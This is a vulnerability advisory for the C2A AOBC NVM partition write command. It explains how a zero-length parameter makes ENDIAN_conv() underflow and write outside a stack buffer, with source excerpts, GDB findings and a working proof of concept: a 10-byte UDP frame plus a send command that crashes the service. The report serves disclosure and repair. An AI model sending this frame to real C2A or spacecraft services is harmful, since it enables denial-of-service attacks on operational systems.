### Overview

- Vendor : ISSL, The University of Tokyo
- Product : C2A AOBC NVM partition command implementation
- Vulnerability Class : Integer Underflow (CWE-191), Out-of-bounds Write (CWE-787)

### Description

A vulnerability was identified in `Cmd_APP_NVM_PARTITION_WRITE_BYTES()` in the C2A AOBC NVM partition command implementation. The command accepts a zero data length because its upper-bound check rejects only lengths greater than `APP_NVM_MANAGER_MAX_CMD_DATA_SIZE`, and its parameter-length equality check also passes at zero. The subsequent `ENDIAN_memcpy()` calls `ENDIAN_conv()`, where `size_t size` is decremented from zero to `SIZE_MAX`; the copy loop then writes outside the destination stack buffer. A single 10-byte UDP command with partition 0, address 0 and length 0 is sufficient. The process terminates with SIGSEGV before reaching the underlying NVM write operation.

### Vulnerability details

`src_user/Applications/UserDefined/Cdh/non_volatile_memory_partition.c:96-124` — the command parses partition, address and length, checks only the upper bound and total parameter length, then copies into `write_data`:

```c
uint8_t length;
ENDIAN_memcpy(&length, param + param_idx, sizeof(uint8_t));
param_idx += sizeof(uint8_t);
if (length > APP_NVM_MANAGER_MAX_CMD_DATA_SIZE) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_PARAMETER);

// The argument is raw, so a size check is required
uint8_t param_len_byte = param_idx + length;
if (CCP_get_param_len(packet) != param_len_byte) return CCP_make_cmd_ret_without_err_code(CCP_EXEC_ILLEGAL_LENGTH);

uint8_t write_data[APP_NVM_MANAGER_MAX_CMD_DATA_SIZE];
ENDIAN_memcpy(write_data, param + param_idx, sizeof(uint8_t) * length);
```

For `length=0`, `param_idx` is 6 and `param_len_byte` is 6, equal to the 6 parameter bytes consumed by partition, address and length. No zero-length rejection occurs.

`Library/endian.c:11-35` — with `IS_LITTLE_ENDIAN` defined by this build, `ENDIAN_memcpy()` calls `ENDIAN_conv()`:

```c
void* ENDIAN_memcpy(void* dest, const void* src, size_t size)
{
#ifdef IS_LITTLE_ENDIAN
  ENDIAN_conv(dest, src, size);
#else
  memcpy(dest, src, size);
#endif

  return dest;
}

void ENDIAN_conv(void* after, const void* before, size_t size)
{
  const uint8_t* bef = (const uint8_t*)before;
  uint8_t* aft = (uint8_t*)after;
  size_t i;

  if (size < 0) return;

  size--;
  for (i = 0; i <= size; i++)
  {
    *(aft + (size - i)) = *(bef + i);
  }
```

`size` is unsigned, so `if (size < 0)` never catches zero. `size--` produces `SIZE_MAX`, and the first iteration writes to `aft[SIZE_MAX]`, immediately before the destination object. Subsequent iterations continue writing toward lower addresses until the process faults.

### PoC

The 10-byte UDP frame is:

```text
69 00 06 00 00 00 00 00 00 00
```

| offset | field | value |
|---|---|---|
| 0-1 | command ID, little endian | `0x0069` |
| 2-3 | parameter length, little endian | `0x0006` |
| 4 | partition | `0` |
| 5-8 | start address, little endian | `0` |
| 9 | data length | `0` |

The attached `poc/poc.bin` contains the complete frame. Send it once to the command UDP port of the same service instance:

```bash
python3 poc/send_steps.py 22571 poc/poc.bin
```

### Observation

The service accepts the declared and actual parameter lengths, then exits with signal 11:

```text
[svc] C2A UDP service listening on 22571
[svc] cmd_id=0x0069 declared_param_len=6 actual_bytes=6
```

```json
{
  "frame_hex": "69000600000000000000",
  "frame_len": 10,
  "ack": "timeout",
  "returncode": -11,
  "signal": 11
}
```

GDB confirms `length=0`, `param_idx=6` and `CCP_get_param_len(packet)=6` at the copy call. Before the first write in `ENDIAN_conv`, `size=18446744073709551615` and the destination is `write_data[-1]`. The faulting instruction is `mov %al,(%rdx)`, a write. The crash occurs before `APP_NVM_PARTITION_write_bytes()` is reached.

A control frame with length 1 and one data byte, `6900070000000000000100`, receives `00000000` and the process remains running.

The following capture shows the actual replay and the diagnostic output described above.

![SIGSEGV after the zero-length NVM write underflow](image/nvm_zero_length_underflow/poc_20261221.png)

### References

- https://github.com/ut-issl/c2a-core (C2A core and `ENDIAN_conv()` upstream)
